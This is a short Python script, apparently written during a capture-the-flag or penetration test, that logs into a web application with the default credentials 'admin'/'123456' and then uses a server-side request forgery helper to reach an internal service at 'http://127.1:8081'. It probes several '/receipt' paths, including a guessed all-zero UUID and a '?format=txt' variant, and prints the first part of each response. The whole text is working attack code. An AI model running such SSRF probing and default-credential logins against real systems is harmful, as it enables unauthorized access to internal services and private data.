from h import login, ssrf
s=login("admin","123456")
for p in ["/receipt/a3642df2-a544-4410-ba03-3aa60b48caf3","/receipt/","/receipt","/receipts",
          "/receipt/00000000-0000-0000-0000-000000000000","/receipt/a3642df2-a544-4410-ba03-3aa60b48caf3?format=txt"]:
    r=ssrf(s,"http://127.1:8081"+p)
    print(p, "=>", (r.get("body") or r.get("error"))[:110].replace("\n"," "))
